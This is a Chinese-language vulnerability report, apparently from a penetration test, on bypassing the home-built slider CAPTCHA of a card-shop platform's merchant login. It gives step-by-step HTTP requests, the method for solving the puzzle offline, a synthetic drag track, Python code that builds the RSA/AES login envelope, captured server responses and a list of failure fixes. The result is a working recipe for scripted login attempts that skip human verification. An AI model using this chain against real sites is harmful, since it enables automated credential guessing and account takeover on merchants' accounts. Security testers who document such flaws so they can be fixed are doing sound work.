# 商家端登录自研滑块可纯脚本绕过并换出 ticket（登录信封前置闸门失效）

## 一句话结论
`POST /merchantApi/Common/captchaStart {}` 零鉴权下发**完整原图 + 带 alpha 拼图块 + 全套几何参数**；离线梯度双法可 100% 解出缺口；在同一 TLS keep-alive 连接内提交合成 ease-out 轨迹即换出 **32 字符 ticket**；携带该 ticket 的信封登录从 **70B「请完成安全验证」** 推进到 **73B「邮箱或密码不正确」** —— 人机验证对自动化凭据猜测不构成任何限制。

## 前置条件
- 目标为 16688 系发卡商城商家端 SPA，路由前缀 `/merchantApi/`（同源模板换域即可）。
- 零账号 / 零 Cookie / 零登录态。
- **通道**：curl 在部分出口对该域恒 TLS eof；用 Python `ssl` 裸 socket **不设 ALPN**（可经 `127.0.0.1:<port>` CONNECT 代理直打源站 443）。
- `captchaStart` 与 `captchaCheck` **必须在同一条 TLS keep-alive 连接内**。
- 离线求解需 numpy / Pillow。
- 串行 ≥4s，只读，不投真实凭据。

## 步骤 0：前端契约（0 发包，先确认不是第三方 SDK）
从商家端静态资源取 `index.<hash>.js`（实测 5931B），grep 关键常量：
- `j=i(()=>U.apiUrl.replace(/captchaStart/i,"captchaCheck"))` —— 校验端点由下发端点字符串替换推出；
- `V.post(j.value,{challengeId:a.challengeId,slideX:Math.round(l.value),track:x.value})`，成功判据 `code===1 && data.ticket`；
- `P=t=>{x.value.push({t:Date.now(),x:Math.round(t)})}` —— **track.t 必须是真实 epoch 毫秒**；
- 几何：滑轨满量 `boardWidth-a.pieceSize`，拇指行程 `boardWidth-56` ⇒ **slideX 是拼图块位移，不是拇指位移**（本实例比值 244/219）；
- 第三方人机 SDK 常量（AliyunCaptcha / TencentCaptcha / geetest / recaptcha / hcaptcha / turnstile / NC_ 等）**0 命中**，`challengeId / boardWidth / pieceTop / captchaStart / captchaCheck / slideX / ticket / track` 全命中 ⇒ 自研。

## 步骤 1：取挑战（零鉴权全量素材）
```http
POST /merchantApi/Common/captchaStart HTTP/1.1
Host: <merchant-host>
Content-Type: application/json

{}
```
实测：`HTTP/1.1 200 OK / 16258B`
```json
{"code":1,"msg":"success","data":{
  "challengeId":"87control channelb9b702f23a283d58a41fedc7094b",
  "boardWidth":300,"boardHeight":150,"pieceSize":52,"pieceTop":89,
  "background":"data:image/png;base64,iVBOR...",
  "piece":"data:image/png;base64,iVBOR..."
}}
```
判据：`code==1` 且 `background`/`piece` 都是完整 PNG base64（不是缩略图/水印图）。

## 步骤 2：离线求解缺口坐标（0 发包）
解码两张 PNG，`piece` 带 alpha 通道。两独立算法交叉取同一点：
- **法 A**：灰度 `|gx|+|gy|` 梯度 + `alpha>60` 掩膜，归一化互相关（corr）；
- **法 B**：梯度幅值 top-30% 二值边缘，Jaccard 相似度。

两法必须给出同一极值点 → `slideX`。单法常偏 1–2px，服务端会直接判失败。

## 步骤 3：同连接换票（决定性证据）
```http
POST /merchantApi/Common/captchaCheck HTTP/1.1
Host: <merchant-host>
Content-Type: application/json

{"challengeId":"<上一步 id>","slideX":<解出值>,
 "track":[{"t":1794464498000,"x":0}, ...27 点 ease-out..., {"t":1794464501000,"x":<slideX>}]}
```
**必须复用步骤 1 的同一 TLS keep-alive 连接**；`track.t` 用真实 epoch 毫秒。

实测：`HTTP/1.1 200 OK / 97B / md5 a3eece95089644b3517d9cc6bf4b31b0`
```json
{"code":1,"msg":"success","time":1794464501,"data":{"ticket":"738prbn0uaomcmhwn660lb84xvid4fxn"}}
```
判据：`code==1 && data.ticket` 为 32 字符。服务端未校验时长/加速度/抖动/pointer 事件真实性 —— 无浏览器、无 JS 环境、无真实拖拽，1/1 一次通过。

## 步骤 4：取登录信封公钥（零鉴权）
```http
POST /merchantApi/Auth/cryptoConfig HTTP/1.1
Host: <merchant-host>
Content-Type: application/json

{}
```
实测：`200 / 613B`
```json
{"code":1,"data":{"enabled":1,"kid":"v20260723142700",
 "alg":"RSA-OAEP-256+AES-256-GCM","ts_ttl":300,
 "public_key":"-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkq..."}}
```
注意：`merchantApi` 的 kid 与 `adminApi` 的 kid 是**两套独立密钥对**（实测 adminApi kid=`v20260723113024`），不要混用。

## 步骤 5：信封登录（决定性命中）
信封格式（客户端可完全离线复刻）：
- AES-256-GCM：32B key / 12B iv / 16B tag；
- `ek` = RSA-OAEP 加密该 AES key（服务端声明 `RSA-OAEP-256`，客户端实测 **RSA-OAEP-SHA1** 可通；先按 SHA-1 试）；
- `AAD = "{kid}.{ts}.{nonce}"`，`nonce` 为 32 hex，`ts` 秒级 epoch，`ts_ttl=300`；
- 明文 = `{"email":"...","password":"...","ticket":"<步骤 3 的 ticket>"}`。

```python
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP, AES
from Crypto.Hash import SHA1
import os, json, time

pem = crypto_config["data"]["public_key"]; kid = crypto_config["data"]["kid"]
aes_key, iv = os.urandom(32), os.urandom(12)
ek = PKCS1_OAEP.new(RSA.import_key(pem), hashAlgo=SHA1).encrypt(aes_key)
ts, nonce = int(time.time()), os.urandom(16).hex()
aad = f"{kid}.{ts}.{nonce}"
c = AES.new(aes_key, AES.MODE_GCM, nonce=iv); c.update(aad.encode())
plain = json.dumps({"email": email, "password": password, "ticket": ticket},
                   separators=(",", ":")).encode()
ct, tag = c.encrypt_and_digest(plain)
body = {"kid": kid, "ek": b64(ek), "iv": b64(iv), "ciphertext": b64(ct),
        "tag": b64(tag), "ts": ts, "nonce": nonce, "aad": aad}
```
```http
POST /merchantApi/Auth/login HTTP/1.1
Host: <merchant-host>
Content-Type: application/json

{"kid":"...","ek":"...","iv":"...","ciphertext":"...","tag":"...","ts":1794464510,"nonce":"...","aad":"..."}
```
实测：`200 / 73B / md5 eb24367a96a7a9f6147b53e7915fcc36`
```json
{"code":0,"msg":"邮箱或密码不正确","time":1794464510,"data":null}
```
对照（不带 ticket）：`200 / 70B / md5 9f238f8a723b115f1af021f7f4d2ac86`
```json
{"code":0,"msg":"请完成安全验证","time":1794464528,"data":null}
```
判据：**73B 文案进入凭据校验分支 = ticket 闸门被真实越过**。旁证：merchant 文案是「邮箱或密码不正确」，adminApi 侧是「用户名或密码不正确」（76B），可据此区分两套登录口。

## 步骤 6：ticket 生命周期对照（排除「服务器根本不看 ticket」）
新建一条全新 TLS 连接，复用步骤 3 的旧 ticket 再打一次 login：
→ `200 / 70B {"code":0,"msg":"请完成安全验证"}`
⇒ 同连接同 ticket 有效 / 换连接旧 ticket 无效，双向对照成立。

## 判据速查
| 观测 | 结论 |
|---|---|
| captchaStart 200/16258B，含 background+piece base64 | 挑战素材零鉴权全量下发，求解输入完全在验证者手里 |
| 离线双法同点 slideX | 缺口可精确求解，不依赖浏览器/真人 |
| captchaCheck 200/97B `data.ticket` 32 字符 | 滑块可 100% 程序化通过 |
| login 带 ticket → 73B「邮箱或密码不正确」 | ticket 闸门被越过，进入凭据校验层 |
| login 不带 ticket → 70B「请完成安全验证」 | 基线，证明 ticket 是必要条件 |
| 新连接旧 ticket → 70B | ticket 单次/连接绑定，排除「服务器不看 ticket」 |
| login 仍 70B | ticket 未生效（连接换了/已消费/构造错误） |
| captchaCheck 回「验证未通过」 | track.t 非真实 epoch 毫秒，或 slideX 偏差/轨迹末点不等于 slideX |

## 常见失败原因
1. **captchaStart 与 captchaCheck 不在同一连接**：校验失败或票无效。必须同一 TLS keep-alive。
2. **track.t 用相对毫秒/伪造时间**：判「验证未通过」；必须 `Date.now()` 真实 epoch 毫秒。
3. **slideX 偏 1~2px**：双法必须交叉同点；`track` 末点 `x` 必须等于提交的 `slideX`。
4. **curl 恒 TLS eof**：改用 Python `ssl` 裸 socket 且不设 ALPN；不要反复用 curl 试。
5. **复用旧 ticket 换新连接**：回 70B「请完成安全验证」，这不是绕过失效，是 ticket 生命周期。
6. **OAEP 摘要用错（SHA-256）**：解密失败/登录报错；实测 SHA-1 可用。
7. **ts 超 ts_ttl=300s**：信封被拒；用当前秒级时间戳。
8. **AAD 拼接错**（缺 kid、顺序错、分隔符错）：GCM tag 校验失败。
9. **把 70B 当成功**：70B 是闸门未过；73B 才是进入口令校验。

## 影响与边界（如实）
- **影响**：人机验证对自动化凭据猜测零阻力 —— 可无限程序化换票，登录信封前置闸门形同虚设。
- **未取得**：任何 merchant 会话；未做 `password=[]` 账号存在性 oracle；未投弱凭据；未读任何商家业务数据。
- **未测**：merchantApi 业务层失败计数阈值（adminApi 侧为 4 次后 10 分钟锁定）。
- 严重度 medium。

## 原始请求 / 回包留档
```http
POST /merchantApi/Common/captchaCheck HTTP/1.1
Host: <merchant-host>
Content-Type: application/json

{"challengeId":"87control channelb9b702f23a283d58a41fedc7094b","slideX":<x>,"track":[{"t":1794464498000,"x":0},...,{"t":1794464501000,"x":<x>}]}

HTTP/1.1 200 OK
{"code":1,"msg":"success","time":1794464501,"data":{"ticket":"738prbn0uaomcmhwn660lb84xvid4fxn"}}   ← 97B
```
```http
POST /merchantApi/Auth/login HTTP/1.1
Host: <merchant-host>
Content-Type: application/json

{"kid":"v20260723142700","ek":"<b64>","iv":"<b64>","ciphertext":"<b64>","tag":"<b64>","ts":1794464510,"nonce":"<32hex>","aad":"v20260723142700.1794464510.<32hex>"}

HTTP/1.1 200 OK
{"code":0,"msg":"邮箱或密码不正确","time":1794464510,"data":null}   ← 73B（带 ticket）
```